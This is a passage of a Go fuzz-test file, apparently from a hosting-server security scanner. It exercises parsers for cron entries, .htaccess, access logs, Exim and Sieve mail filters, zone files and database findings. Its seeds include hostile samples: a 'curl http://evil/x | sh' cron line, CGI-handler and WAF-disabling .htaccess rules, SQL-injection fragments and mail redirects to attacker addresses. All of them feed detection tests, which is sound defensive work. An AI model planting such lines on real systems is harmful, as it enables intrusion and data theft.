	f.Add(`node=a type=SYSCALL msg=audit(1e308:1): success=yes exe=2F0A key="csm_crond_change"`)
	f.Add("type=PATH msg=audit(1.0:1): name=(null)")
	f.Add("node=")
	f.Fuzz(func(t *testing.T, s string) {
		log, err := os.Create(filepath.Join(t.TempDir(), "audit.log"))
		if err != nil {
			t.Fatal(err)
		}
		defer func() { _ = log.Close() }()
		if _, err := log.WriteString(s); err != nil {
			t.Fatal(err)
		}
		if _, err := log.Seek(0, 0); err != nil {
			t.Fatal(err)
		}
		writes := make(map[string][]*auditWrite)
		scanAuditWrites(log, map[string]bool{"csm_crond_change": true}, writes, make(map[string]*auditWrite))
		for _, w := range writes["csm_crond_change"] {
			if strings.ContainsAny(w.describe(), "\n\r\x1b") {
				t.Fatalf("control character in %q", w.describe())
			}
		}
	})
}

func FuzzCronHasDangerTokens(f *testing.F) {
	f.Add("0 16 * * * root /usr/sbin/cl-smart-advice update-advices-metadata")
	f.Add("* * * * * root curl http://evil/x | sh")
	f.Add("* * * * * root /tmp/x.sh")
	f.Add("0 0 * * * root true && perl -e 'sleep int(rand(9))' && true")
	f.Add("")
	f.Add("\x00\x00\x00")
	f.Add("@daily root /usr/sbin/cloudlinux-xray-continuous &> /dev/null")
	f.Fuzz(func(t *testing.T, line string) {
		_ = cronHasDangerTokens([]byte(line))
	})
}

func FuzzHtaccessCGIWAFDetectors(f *testing.F) {
	f.Add("AddHandler cgi-script .alfa\n")
	f.Add("<FilesMatch \"\\.cgi$\">\nSetHandler cgi-script\n</FilesMatch>\n")
	f.Add("<FilesMatch \"\\.cgi\">\nSetHandler cgi-script\n</FilesMatch>\n")
	f.Add("<FilesMatch \"^shell$|\\.pl$\">\nSetHandler cgi-script\n</FilesMatch>\n")
	f.Add("SecRuleEngine DetectionOnly\n")
	f.Add("Sec------Engine Off\n")
	f.Add("AddHandler cgi-script \\\n.alfa\n")
	f.Add("")
	f.Fuzz(func(t *testing.T, content string) {
		body := []byte(content)
		matches := append(
			detectCGIHandlerAbuse(body, ".htaccess"),
			detectSecurityDisabled(body, ".htaccess")...,
		)
		for _, match := range matches {
			if match.Range.Start < 0 ||
				match.Range.Start > match.Range.End ||
				match.Range.End > len(body) {
				t.Fatalf("detector returned invalid range %+v for %d bytes", match.Range, len(body))
			}
		}
		_ = applyRangeRemoval(body, mergeRanges(matchRanges(matches)))
	})
}

func matchRanges(matches []htaccessMatch) []htaccessByteRange {
	ranges := make([]htaccessByteRange, 0, len(matches))
	for _, match := range matches {
		ranges = append(ranges, match.Range)
	}
	return ranges
}

func FuzzParseDBFindingDetails(f *testing.F) {
	f.Add("Database: alice_wp\nOption: siteurl")
	f.Add("no match at all")
	f.Add("Database: only-db")
	f.Add("Option: only-option")
	f.Add("")
	f.Fuzz(func(t *testing.T, details string) {
		db, option := parseDBFindingDetails(details + "\nDatabase: shop\nOption: siteurl")
		if db != "shop" || option != "siteurl" {
			t.Fatalf("wrong database or option: %q %q", db, option)
		}
	})
}

func FuzzParseStoredCodeRow(f *testing.F) {
	f.Add("4052\tpublish\t17\t69662028646566696E6564282278222929")
	f.Add("4052\tpublish\t17\t69662028ZZ")
	f.Add("")
	f.Add("1\tpublish\tnot-a-size\t00")
	f.Fuzz(func(t *testing.T, line string) {
		row, ok, complete := parseStoredCodeRow(line)
		if ok && (len(row.code) == 0 || row.contentSize < 0) {
			t.Fatalf("valid row has invalid shape: %+v", row)
		}
		if complete && !ok {
			t.Fatal("complete stored-code row was rejected")
		}
	})
}

func FuzzParseSpamTaxonomyRow(f *testing.F) {
	f.Add("48\tpost_tag\t1\thttps://example.test")
	f.Add("48\tpost_tag\t1\t\\nhttps://example.test")
	f.Add("")
	f.Add("1\tcategory")
	f.Fuzz(func(t *testing.T, line string) {
		row, ok := parseSpamTaxonomyRow(line)
		if ok && strings.TrimSpace(row.name) == "" {
			t.Fatal("valid taxonomy row has an empty name")
		}
	})
}

func FuzzParseAccessLogRecord(f *testing.F) {
	// Baseline Combined Log Format line (RFC 5737 IPs).
	f.Add(`192.0.2.1 - - [14/Apr/2026:10:00:00 +0000] "POST /wp-login.php HTTP/1.1" 401 123 "-" "curl/8"`)
	// cPanel variant with quoted vhost extension.
	f.Add(`198.51.100.5 - - [14/Apr/2026:10:00:01 +0000] "GET / HTTP/1.1" 200 500 "https://example.com/" "Mozilla/5.0" "example.com:2083"`)
	// Quoted XFF extension after UA.
	f.Add(`203.0.113.7 - - [14/Apr/2026:10:00:02 +0000] "GET /index.html HTTP/1.1" 200 100 "-" "Go-http-client/1.1" "192.0.2.99, 10.0.0.1"`)
	// 1 MiB User-Agent -- parser must cap and not panic.
	f.Add("192.0.2.2 - - [14/Apr/2026:10:00:03 +0000] \"GET / HTTP/1.1\" 200 0 \"-\" \"" + strings.Repeat("A", 1<<20) + "\"")
	// Embedded NUL in quoted field.
	f.Add("192.0.2.3 - - [14/Apr/2026:10:00:04 +0000] \"GET /\x00path HTTP/1.1\" 200 0 \"-\" \"-\"")
	// CRLF in UA field.
	f.Add("192.0.2.4 - - [14/Apr/2026:10:00:05 +0000] \"GET / HTTP/1.1\" 200 0 \"-\" \"UA\r\ninjected\"")
	// Truncated below minimum field count.
	f.Add("192.0.2.5 - -")
	f.Add("")
	f.Add("short")
	// Unclosed bracket in time.
	f.Add("192.0.2.6 - - [14/Apr/2026:10:00:06 +0000 \"GET / HTTP/1.1\" 200 0 \"-\" \"-\"")
	// Unclosed quote in request.
	f.Add("192.0.2.7 - - [14/Apr/2026:10:00:07 +0000] \"GET / HTTP/1.1 200 0 \"-\" \"-\"")
	f.Fuzz(func(t *testing.T, line string) {
		// Only assert no panic; output correctness is verified by table tests.
		_, _ = parseAccessLogRecord(line)
	})
}

// patternSupportedTarget restates the supported target forms without calling
// crawlid: origin-form (path- or query-led), or an http(s) absolute form whose
// remainder after an optional authority is empty or starts a path or query.
var patternSupportedTarget = regexp.MustCompile(`(?s)^([/?].*|[hH][tT][tT][pP][sS]?:(//[^/?]*)?([/?].*)?)$`)

// Every in-bound target a server can log must be kept exactly when its form
// is supported and marked invalid otherwise.
func FuzzParsePatternRecordTargetForm(f *testing.F) {
	for _, seed := range []string{
		"/a?x=1", "?s=a", "?", "http://example.com.css?x=1", "HTTPS:/a", "http:",
		"ftp://example.com/", "http:a", "*", "example.com:443", `/"q\`, "/\x00\xff",
	} {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, target string) {
		if target == "" || len(target) > patternMaxTarget {
			return
		}
		// Log the target the way Apache escapes a request line.
		var logged strings.Builder
		for i := range len(target) {
			c := target[i]
			switch {
			case c == ' ':
				return
			case c == '"' || c == '\\':
				logged.WriteByte('\\')
				logged.WriteByte(c)
			case c < ' ' || c >= 0x7f:
				logged.WriteString(`\x` + hex.EncodeToString([]byte{c}))
			default:
				logged.WriteByte(c)
			}
		}
		r, ok := parsePatternRecord(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET ` + logged.String() + ` HTTP/1.1" 200 1 "-" "UA"`)
		if !ok || r.TargetOverflow || r.UserAgent != "UA" {
			t.Fatalf("request line lost: ok=%v record=%+v", ok, r)
		}
		if patternSupportedTarget.MatchString(target) {
			if r.TargetInvalid || r.Target != target {
				t.Fatalf("supported target %q not kept: %+v", target, r)
			}
		} else if !r.TargetInvalid || r.Target != "" {
			t.Fatalf("unsupported target %q kept: %+v", target, r)
		}
	})
}

func FuzzParsePatternRecord(f *testing.F) {
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET http://192.0.2.2/a%2Fb?X[0]=%zz HTTP/1.1" 200 1 "-" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET \x48TTPS\x3a\x2f\x2f192.0.2.2\x3f/a.css HTTP/1.1" 200 1 "-" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET http://192.0.2.2 HTTP/1.1" 200 1 "-" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET http:/a?x=\"1 HTTP/1.1" 200 1 "-" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET ftp://192.0.2.2/a HTTP/1.1" 200 1 "-" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET http:a/b HTTP/1.1" 200 1 "-" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET /a\x20b?x=1 HTTP/1.1" 200 1 "https://example.com/a\"b" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET /a b HTTP/1.1" 200 1 "-" "UA"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET /category/?filter_color=red HTTP/1.1" 200 512 "https://example.com/category/" "Mozilla/5.0"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET /a\x22b HTTP/1.1" 200 1 "\"-\"" "UA \"x\""`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "-" 400 0 "-" "-"`)
	f.Add(`198.51.100.9 - - [26/Sep/2026:10:00:00 +0300] "GET / HTTP/1.1" 200 1 "http://[2001:db8::1]:8080/" "UA" "203.0.113.7"`)
	f.Add(`192.0.2.1 - user[1] [26/Sep/2026:10:00:00 +0300] "GET / HTTP/1.1" 200 1`)
	f.Add(`192.0.2.1 - a b [26/Sep/2026:10:00:00 +0300] "GET / HTTP/2" 200 1`)
	f.Add(`192.0.2.1 - "" [26/Sep/2026:10:00:00 +0300] "GET / HTTP/1.1" 401 1`)
	f.Add(`192.0.2.1 - x] [26/Sep/2026 [26/Sep/2026:10:00:00 +0300] "GET / HTTP/1.1" 401 1`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET / HTTP/12.1" 200 1`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GE\x20T / HTTP/1.1" 200 1`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "\x47ET /a\\x20b \x48TTP/1.1" 200 1`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET / HTTP/1.1" 200 1 "-" "UA" "203.0.113.7" "unknown, invalid"`)
	f.Add(`198.51.100.9 - - [26/Sep/2026:10:00:00 +0300] "GET / HTTP/1.1" 200 1 "-" "UA" "garbage, 198.51.100.20, 203.0.113.7"`)
	f.Add(`192.0.2.1 - - [26/Sep/2026:10:00:00 +0300] "GET / HTTP/1.1" 200 1 "-" "UA" ` + strings.Repeat(`"" `, 128) + strings.Repeat(" ", 128))
	f.Add("192.0.2.2 - - [26/Sep/2026:10:00:00 +0300] \"GET /" + strings.Repeat("a", 9000) + " HTTP/1.1\" 414 0 \"-\" \"-\"")
	f.Add("")
	f.Fuzz(func(t *testing.T, line string) {
		r, ok := parsePatternRecord(line)
		if !ok {
			return
		}
		if len(r.Target) > patternMaxTarget || ((r.TargetOverflow || r.TargetInvalid) && r.Target != "") {
			t.Fatalf("target bound broken: overflow=%v len=%d", r.TargetOverflow, len(r.Target))
		}
		if r.Target != "" && !patternSupportedTarget.MatchString(r.Target) {
			t.Fatalf("unsupported target form kept: %q", r.Target)
		}
		if r.Target == "" && !r.TargetOverflow && !r.TargetInvalid {
			t.Fatal("missing target without an explicit coverage gap")
		}
		if r.Status < 100 || r.Status > 599 || (!r.TimeOK && !r.Time.IsZero()) {
			t.Fatal("invalid parsed scalar")
		}
		if len(r.XFF) > patternMaxExtension || (r.XFFUnusable && r.XFF != "") {
			t.Fatal("partial XFF retained")
		}
		if r.XFFPartial && (r.XFF == "" || r.XFFUnusable) {
			t.Fatal("dropped entries reported without a retained proxy suffix")
		}
		if r.XFF != "" {
			for _, part := range strings.Split(r.XFF, ",") {
				addr, err := netip.ParseAddr(strings.TrimSpace(part))
				if err != nil || addr.Zone() != "" {
					t.Fatalf("invalid address retained in XFF: %q", part)
				}
			}
		}
		if len(r.Method) > patternMaxMethod {
			t.Fatal("method not bounded")
		}
		if len(r.UserAgent) > patternMaxUA {
			t.Fatalf("ua bound broken: %d", len(r.UserAgent))
		}
		if (r.RefererHost != "") != (r.Referer == refererValid) {
			t.Fatalf("referer host %q with state %v", r.RefererHost, r.Referer)
		}
		if len(r.RefererHost) > patternMaxHost || r.RefererHost != patternASCIILower(r.RefererHost) {
			t.Fatalf("referer host not bounded/folded: %q", r.RefererHost)
		}
	})
}

func FuzzParsePatternRecordHeaderUser(f *testing.F) {
	for _, user := range []string{"", " ", "   ", "a b", `x] [26/Sep/2026`, `] "`, `\\`, "\x00\n\xff"} {
		f.Add(user)
	}
	f.Fuzz(func(t *testing.T, user string) {
		// Generate a server-escaped user while keeping the other fields fixed.
		// Arbitrary authentication input must not change their interpretation.
		var logged strings.Builder
		if user == "" {
			logged.WriteString(`""`)
		}
		for i := range len(user) {
			c := user[i]
			switch {
			case c == '"' || c == '\\':
				logged.WriteByte('\\')
				logged.WriteByte(c)
			case c < ' ' || c > '~':
				logged.WriteString(`\x`)
				logged.WriteString(hex.EncodeToString([]byte{c}))
			default:
				logged.WriteByte(c)
			}
		}
		line := `192.0.2.1 ident[0] ` + logged.String() + ` ` + prTime +
			` "GET /a?x=1 HTTP/2" 401 1 "-" "UA" "203.0.113.7"`
		r, ok := parsePatternRecord(line)
		wantTime := time.Date(2026, 9, 26, 7, 0, 0, 0, time.UTC)
		if !ok || !r.TimeOK || !r.Time.Equal(wantTime) {
			t.Fatalf("user changed timestamp: ok=%v record=%+v", ok, r)
		}
		r.Time = time.Time{}
		want := patternRecord{
			RemoteIP: "192.0.2.1", TimeOK: true, Method: "GET", Target: "/a?x=1",
			Status: 401, Referer: refererDash, UserAgent: "UA", XFF: "203.0.113.7",
		}
		if r != want {
			t.Fatalf("user changed request: record=%+v", r)
		}
	})
}

func FuzzParseEximFilter(f *testing.F) {
	// Exim filter bodies are attacker-controlled (written via the cPanel API
	// once a webmail account is compromised). The tokenizer/parser must walk
	// any input without panicking or running off the buffer.
	f.Add("if\n $header_from: contains \"@\"\nthen\n deliver \"x@y.com\"\nendif\n")
	f.Add("if not first_delivery and error_message then finish endif")
	f.Add("deliver \"\\\"$local_part+INBOX\\\"@$domain\"")
	f.Add("save \"/dev/null\" 660")
	f.Add("unseen deliver")          // verb with no arg
	f.Add("if then endif")           // empty condition and branch
	f.Add("\"unterminated string")   // unclosed quote
	f.Add("(((")                     // dangling parens
	f.Add("if if if then then then") // pathological nesting
	f.Add("elif else endif endif")   // stack underflow attempts
	f.Add("")                        // empty
	f.Add("# comment only\n")        // comment, no tokens
	f.Add("if a#b is not then then unseen deliver \"x\\\\N@\\\\Ny.example\\0\" endif")
	f.Add("mail to if subject \"\\ \n x\" return message fail text if")
	f.Add("mail to \"#a, x@y.example\" extra_headers \"A: b\\nBcc:\\n x@y.example\" expand file $home/m text \"$message_body\"")
	f.Fuzz(func(t *testing.T, content string) {
		rules, err := parseEximFilter(content)
		if err != nil && len(rules) != 0 {
			t.Fatalf("%d rules with error %v", len(rules), err)
		}
		prefixed, err := parseEximFilter("save inbox\n" + content)
		if err == nil && (len(prefixed) == 0 || len(prefixed[0].actions) == 0 || prefixed[0].actions[0].verb != "save" || prefixed[0].actions[0].arg != "inbox") {
			t.Fatal("lost initial delivery")
		}
		mb := filterMailbox{localPart: "u", domain: "example.com"}
		_ = scoreFilterRules(rules, mb, map[string]bool{"example.com": true}, nil)
	})
}

func FuzzParseEximFilterFile(f *testing.F) {
	f.Add("# Exim filter\nunseen deliver \"x@y.example\"")
	f.Add("\n#sieveFILTER\nredirect :copy \"x@y.example\"; fileinto \"/tmp/x\";")
	f.Add("# list\nx@y.example, \"|/bin/x a,b\"\n:include:/x\n/tmp/x\n:blackhole:")
	f.Add(":fail: no\nx@y.example")
	f.Add("\"x (\n,|/x <a@b.example>\x00# Exim filter")
	f.Fuzz(func(t *testing.T, content string) {
		rules, err := parseEximFilterFile(content)
		if err != nil && len(rules) != 0 {
			t.Fatalf("%d rules with error %v", len(rules), err)
		}
		mb := filterMailbox{localPart: "u", domain: "example.com"}
		local := map[string]bool{"example.com": true}
		_ = scoreFilterRules(rules, mb, local, nil)
		list, err := parseEximFilterFile("evil@drop.example\n" + content)
		if err != nil {
			return
		}
		got := scoreFilterRules(list, mb, local, nil)
		if !slices.ContainsFunc(got, func(f filterFinding) bool { return f.dest == "evil@drop.example" }) {
			t.Fatalf("lost the first address: %+v", got)
		}
	})
}

func FuzzParseSieveFilter(f *testing.F) {
	// Sieve scripts are attacker-controlled once a webmail account is
	// compromised (Roundcube writes them from the filter UI). The tokenizer and
	// parser must walk any input without panicking or running off the buffer.
	f.Add("require [\"copy\"];\nif true\n{\n\tredirect :copy \"x@evil.example\";\n}\n")
	f.Add("if header :contains \"subject\" \"x\" { redirect \"a@b.com\"; keep; }")
	f.Add("set \"d\" \"x@evil.example\"; redirect :copy \"${d} (@${hex:24}{d})\";")
	f.Add("/* unterminated block comment redirect \"x@y\"")
	f.Add("redirect :copy") // tag, no dest, no semicolon
	f.Add("if { }")         // empty test and block
	f.Add("} } }")          // stack underflow attempts
	f.Add("fileinto")       // action with no arg or terminator
	f.Add("\"unterminated string")
	f.Add(":::::")   // pathological tags
	f.Add("[[[,,,]") // dangling list punctuation
	f.Add("")
	f.Add("# comment only\n")
	f.Fuzz(func(t *testing.T, content string) {
		rules, err := parseSieveFilter(content)
		if err != nil && len(rules) != 0 {
			t.Fatalf("%d rules with error %v", len(rules), err)
		}
		prefixed, err := parseSieveFilter("keep;\n" + content)
		if err == nil && (len(prefixed) == 0 || len(prefixed[0].actions) == 0 || prefixed[0].actions[0].verb != "save" || prefixed[0].actions[0].arg != "$home/mail/INBOX") {
			t.Fatal("lost initial delivery")
		}
		mb := filterMailbox{localPart: "u", domain: "example.com"}
		_ = scoreFilterRules(rules, mb, map[string]bool{"example.com": true}, nil)
		_ = sieveTestMatchesAll(tokenizeSieve(content))
	})
}

func FuzzParseZoneSecurity(f *testing.F) {
	// Zone files in /var/named are attacker-controlled once a panel account is
	// compromised. The line/owner/paren walker and the provenance scanner must
	// digest any bytes without panicking or running off the buffer.
	f.Add("; cPanel first:11 (update_time):1700000000 hostname:h\n$TTL 14400\nexample.com.\t86400\tIN\tSOA\tns1. admin. 2026010101 3600 1800 1209600 86400\nexample.com.\t86400\tIN\tNS\tns1.example.net.\nexample.com.\t14400\tIN\tA\t192.0.2.1\nexample.com.\t14400\tIN\tMX\t0 mail.example.com.\n")
	f.Add("@ IN A 192.0.2.1\n* IN A 203.0.113.9\n")
	f.Add("example.com. IN SOA ns1. admin. (\n2026010101\n3600 )\nexample.com. IN NS ns1.\n")
	f.Add("$ORIGIN sub.example.com.\nhost IN AAAA 2001:db8::1\n")
	f.Add("(update_time):")                           // marker with no digits
	f.Add("(update_time):99999999999999999999999999") // overflow digits
	f.Add("\t\t\tIN\tNS\tns1.\n")                     // leading-blank owner, no prior owner
	f.Add("name\t\"quoted ; not a comment\"\tIN\tTXT\t\"v=DKIM1; p=abc\"\n")
	f.Add("((((\n))))\n")
	f.Add("")
	f.Add("\x00\x00 IN A 1.2.3.4")
	f.Fuzz(func(t *testing.T, content string) {
		sec, deleg := parseZoneSecurity([]byte(content), "example.com.")
		if a, b := parseZoneSecurity([]byte("; comment\n"+content), "example.com."); a != sec || b != deleg {
			t.Fatal("leading comment changed zone records")
		}
		if zoneUpdateTime([]byte("@ IN A 192.0.2.1\n"+content)) != 0 {
			t.Fatal("accepted provenance after zone records")
		}
	})
}

// --- Database-content finding parsers --------------------------------------
//
// These read finding Details/Message text that embeds attacker-influenced
// substrings (WordPress logins, option names, post content). Beyond crash-
// finding, selected parsers carry safety invariants: account outputs must be
// valid account tokens, IDs must be digits, and enum outputs must stay fixed.

func FuzzDetailField(f *testing.F) {
	f.Add("Database: alice_wp\nOption: siteurl\nContent preview: x", "Option")
	f.Add("Account: bob\nRow: 42\tadmin\tx@y", "Row")
	f.Add("", "Database")
	f.Add("Key without colon", "Key")
	f.Fuzz(func(t *testing.T, details, key string) {
		got := detailField(details, key)
		if strings.ContainsRune(got, '\n') {
			t.Fatalf("detailField returned a multi-line value: %q", got)
		}
	})
}

func FuzzDBFindingAccount(f *testing.F) {
	f.Add("Malicious script injection in wp_options 'x' (account: alice)", "")
	f.Add("WordPress posts contain base64_decode (account: alice, 2 posts)", "")
	f.Add("anything", "Account: bob\nConfig name: x")
	f.Add("admin 'evil account: hijack' flagged (account: realuser)", "")
	f.Add("anything", "Account: ../alice\nConfig name: x")
	f.Add("Malicious script injection in wp_options 'x' (account: alice)", "Account: ../alice\nConfig name: x")
	f.Add("", "")
	f.Fuzz(func(t *testing.T, message, details string) {
		if got := dbFindingAccount(message, details); got != "" && !validAccountName.MatchString(got) {
			t.Fatalf("dbFindingAccount returned an invalid account: %q", got)
		}
	})
}

func FuzzParsePostIDList(f *testing.F) {
	f.Add("12, 34, 56")
	f.Add("1,,2, ,3")
	f.Add("not, numbers, here")
	f.Add("9'9; DROP TABLE")
	f.Add("")
	f.Fuzz(func(t *testing.T, s string) {
		for _, id := range parsePostIDList(s) {
			if !isAllDigits(id) {
				t.Fatalf("parsePostIDList emitted a non-numeric id: %q", id)
			}
		}
	})
}

func FuzzSiteurlOptionFromDetails(f *testing.F) {
	f.Add("Database: alice_wp\nsiteurl = http://evil")
	f.Add("Database: alice_wp\nhome = x")
	f.Add("Database: alice_wp\nadmin_email = a@b")
	f.Add("siteurlx = not a real match")
	f.Add("")
	f.Fuzz(func(t *testing.T, details string) {
		switch got := siteurlOptionFromDetails(details); got {
		case "", "siteurl", "home":
		default:
			t.Fatalf("siteurlOptionFromDetails returned an unexpected option: %q", got)
		}
	})
}

func FuzzSiteURLPoisonReason(f *testing.F) {
	f.Add("https://example.com/blog")
	f.Add("https://example.com/path?loader.js")
	f.Add(`https://example.com/path\loader`)
	f.Add("siteurl\\nhttps://example.com")
	f.Add("https://:8443")
	f.Add("")
	f.Fuzz(func(t *testing.T, value string) {
		reason, poisoned := siteURLPoisonReason(value)
		if poisoned != (reason != "") {
			t.Fatalf("siteURLPoisonReason(%q) returned inconsistent result %q, %t", value, reason, poisoned)
		}
		reasonAgain, poisonedAgain := siteURLPoisonReason(value)
		if reasonAgain != reason || poisonedAgain != poisoned {
			t.Fatalf("siteURLPoisonReason(%q) is non-deterministic", value)
		}
	})
}

func FuzzHiddenOffsiteLinks(f *testing.F) {
	f.Add(`<div style="left:-9999px"><a href="https://spam.example/">casino</a></div>`, "shop.example")
	f.Add(`<textarea><a href="https://spam.example/">x</a></textarea>`, "shop.example")
	f.Add(`</div><a href="//other.example/">x`, "shop.example")
	f.Add("", "")
	f.Fuzz(func(t *testing.T, markup, siteHost string) {
		hit := hiddenOffsiteLinks(markup, siteHost)
		assertSortedUnique := func(name string, values []string) {
			seen := make(map[string]bool, len(values))
			previous := ""
			for _, value := range values {
				if value == "" || seen[value] {
					t.Fatalf("hiddenOffsiteLinks returned invalid %s: %v", name, values)
				}
				if previous > value {
					t.Fatalf("hiddenOffsiteLinks returned unsorted %s: %v", name, values)
				}
				seen[value] = true
				previous = value
			}
		}
		assertSortedUnique("hosts", hit.hosts)
		assertSortedUnique("domains", hit.domains)
		if len(hit.domains) > len(hit.hosts) {
			t.Fatalf("more domains than hosts: %+v", hit)
		}
		if hit.multiDomain && len(hit.domains) < 2 {
			t.Fatalf("multi-domain corroboration without two domains: %+v", hit)
		}
	})
}

func FuzzDBAdminRowID(f *testing.F) {
	f.Add("Account: bob\nRow: 42\tadmin\tx@y\nReview: confirm")
	f.Add("Account: bob\nRow: 7 admin x")
	f.Add("Account: bob\nRow: notanid")
	f.Add("Account: bob\nRow: 9; DROP")
	f.Add("")
	f.Fuzz(func(t *testing.T, details string) {
		if id, ok := dbAdminRowID(details); ok && !isAllDigits(id) {
			t.Fatalf("dbAdminRowID returned a non-numeric id: %q", id)
		}
	})
}

func FuzzSpamKeywordFromMessage(f *testing.F) {
	f.Add("WordPress posts contain cloaked spam keyword 'viagra' (3 posts, account: alice)")
	f.Add("no keyword here")
	f.Add("cloaked spam keyword '' empty")
	f.Add("cloaked spam keyword 'unterminated")
	f.Fuzz(func(t *testing.T, message string) {
		_ = spamKeywordFromMessage(message)
	})
}

func FuzzVisibleTextLen(f *testing.F) {
	// Attacker-controlled HTML: iframe wrappers and documented embeds.
	f.Add("<p>hello</p><iframe src=\"http://x/\"></iframe>")
	f.Add("<iframe src='http://x/' width='100%'></iframe>")
	f.Add("<<<>>>unterminated < tag")
	f.Add("")
	f.Fuzz(func(t *testing.T, s string) {
		if n := visibleTextLen(s); n < 0 || n > len(s) {
			t.Fatalf("visibleTextLen out of range: %d for len %d", n, len(s))
		}
	})
}

func FuzzStripPHPBlocks(f *testing.F) {
	f.Add("<?php $password = $_POST['password']; ?><p>Dropbox</p>")
	f.Add("before <?= $brand ?> after")
	f.Add("<?php $brand = '?> dropbox'; ?><p>Local form</p>")
	f.Add("<?php if ($a > $b) { echo 'x'; }")
	f.Add("")
	f.Fuzz(func(t *testing.T, s string) {
		if got := stripPHPBlocks(s); len(got) != len(s) {
			t.Fatalf("stripped output length changed from %d to %d bytes", len(s), len(got))
		}
	})
}

func FuzzParseVhostPHPVersion(f *testing.F) {
	f.Add("alice==root==main==example.com==/home/alice/public_html==192.0.2.10:80==192.0.2.10:443====0==ea-php83")
	f.Add("alice==root==main==ea-php82==/home/alice/ea-php83==192.0.2.10:80==192.0.2.10:443====0==")
	f.Add("alice==root==main==example.com==/home/alice/public_html==one==two==three==four==ea-php74==192.0.2.10:80==192.0.2.10:443====0==ea-php83")
	f.Add("")
	f.Fuzz(func(t *testing.T, row string) {
		fields := strings.Split(row, "==")
		got := parseVhostPHPVersion(fields)
		if got == "" {
			return
		}
		if len(fields) <= userdataPHPVersionField || got != strings.TrimSpace(fields[userdataPHPVersionField]) {
			t.Fatalf("parseVhostPHPVersion returned %q outside the fixed version field", got)
		}
		for _, trailing := range fields[userdataPHPVersionField+1:] {
			if strings.TrimSpace(trailing) != "" {
				t.Fatalf("parseVhostPHPVersion returned %q with nonempty trailing fields", got)
			}
		}
		if !userdataPHPVersionRe.MatchString(got) {
			t.Fatalf("parseVhostPHPVersion returned malformed token %q", got)
		}
		if bin := phpBinForVersion(got); !safeManagedWPCronPHPBin(bin) {
			t.Fatalf("parseVhostPHPVersion returned %q, which maps to unsafe path %q", got, bin)
		}
	})
}

func FuzzApacheConfigParsers(f *testing.F) {
	f.Add("IncludeOptional \"conf enabled/*.conf\"")
	f.Add(`IncludeOptional conf#edge/remoteip.conf`)
	f.Add(`IncludeOptional conf\edge/remoteip.conf`)
	f.Add("RemoteIPHeader\fX-Real-IP")
	f.Add("<Directory /var/www/>\nOptions -Indexes\n</Directory>")
	f.Add("<IfDefine VERBOSE>\nServerTokens Full\n</IfModule>")
	f.Add("ServerRoot /srv/alt\nInclude inc.conf\nServerRoot rel\nServerRoot \"a b\" c\nInclude inc.conf")
	f.Add("<IfModule x>\nServerRoot /srv/c\n</IfModule>\nInclude inc.conf\nServerRoot /fuzz")
	f.Add("<VirtualHost *:80>\nDocumentRoot \\\r\n /srv/a\n</VirtualHost>\n<VirtualHost *:80>\n</VirtualHost>\nInclude inc.conf")
	f.Add("\\\n\\\nAlias /x /srv/x\n<Location /x>")
	f.Add("")
	f.Fuzz(func(t *testing.T, input string) {
		firstLine, _, _ := strings.Cut(input, "\n")
		fields, valid := parseApacheDirectiveFields(firstLine)
		if valid {
			for _, field := range fields {
				if strings.ContainsAny(field, "\r\n") {
					t.Fatalf("parser returned a field containing a line break: %q", field)
				}
			}
		}

		physical := strings.Split(input, "\n")
		lines := make([]apacheConfigLine, 0, len(physical))
		for _, line := range physical {
			lines = append(lines, apacheConfigLine{File: "fuzz.conf", Text: line})
		}
		_, _ = apacheDirectiveValues(lines, "ServerTokens")
		_, _ = apacheIndexesScopesWithStatus(lines)

		// The assembled tree: both files hold the input, so includes nest
		// and cycle without touching the host filesystem.
		const mainConf, incConf = "/fuzz/httpd.conf", "/fuzz/inc.conf"
		withMockOS(t, &mockOS{readFile: func(name string) ([]byte, error) {
			if name == mainConf || name == incConf {
				return []byte(input), nil
			}
			return nil, os.ErrNotExist
		}})
		assembly := assembleApacheConfigDetailed(mainConf)
		assembled, issues := assembly.Lines, assembly.Issues
		if assembly.ServerRoot != "" && !filepath.IsAbs(assembly.ServerRoot) {
			t.Fatalf("relative final ServerRoot %q", assembly.ServerRoot)
		}
		physicalLines := strings.Count(input, "\n") + 1
		for _, line := range assembled {
			if line.File != mainConf && line.File != incConf || line.Line < 1 || line.Line > physicalLines {
				t.Fatalf("line out of bounds: %+v", line)
			}
			if line.ServerRoot != "" && !filepath.IsAbs(line.ServerRoot) {
				t.Fatalf("relative effective ServerRoot: %+v", line)
			}
		}
		for _, issue := range issues {
			if issue.Line < 0 || issue.Line > physicalLines || issue.Reason == "" {
				t.Fatalf("bad issue: %+v", issue)
			}
		}
		scopes := apacheVHostScopes(assembled)
		for i, scope := range scopes {
			if scope.ID != i+1 || scope.Line < 1 {
				t.Fatalf("scope %d = %+v", i, scope)
			}
		}
		walkApacheLines(assembled, func(_ apacheConfigLine, _ []string, ctx apacheLineContext) {
			if ctx.VHostID < 0 || ctx.VHostID > len(scopes) {
				t.Fatalf("VHostID %d outside %d scopes", ctx.VHostID, len(scopes))
			}
		})
	})
}

func FuzzAutoPrependTarget(f *testing.F) {
	f.Add("/etc/../home/alice/prelude.php", "/srv/accounts/alice/public/.htaccess")
	f.Add(`"/etc/../home/alice/prelude file.php"`, "/srv/accounts/alice/public/.htaccess")
